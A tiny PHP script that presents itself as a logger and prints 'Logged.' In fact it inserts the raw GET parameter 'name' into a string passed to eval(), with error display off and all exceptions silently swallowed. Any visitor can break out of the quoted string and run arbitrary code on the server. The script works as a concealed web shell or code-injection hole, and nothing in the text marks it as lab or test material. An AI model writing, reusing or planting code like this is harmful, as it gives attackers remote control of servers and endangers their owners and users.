<?php
ini_set('display_errors', '0');
try {
    eval('$entry = \'' . ($_GET['name'] ?? '') . '\';');
} catch (Throwable $e) {
}
echo '<p>Logged.</p>';
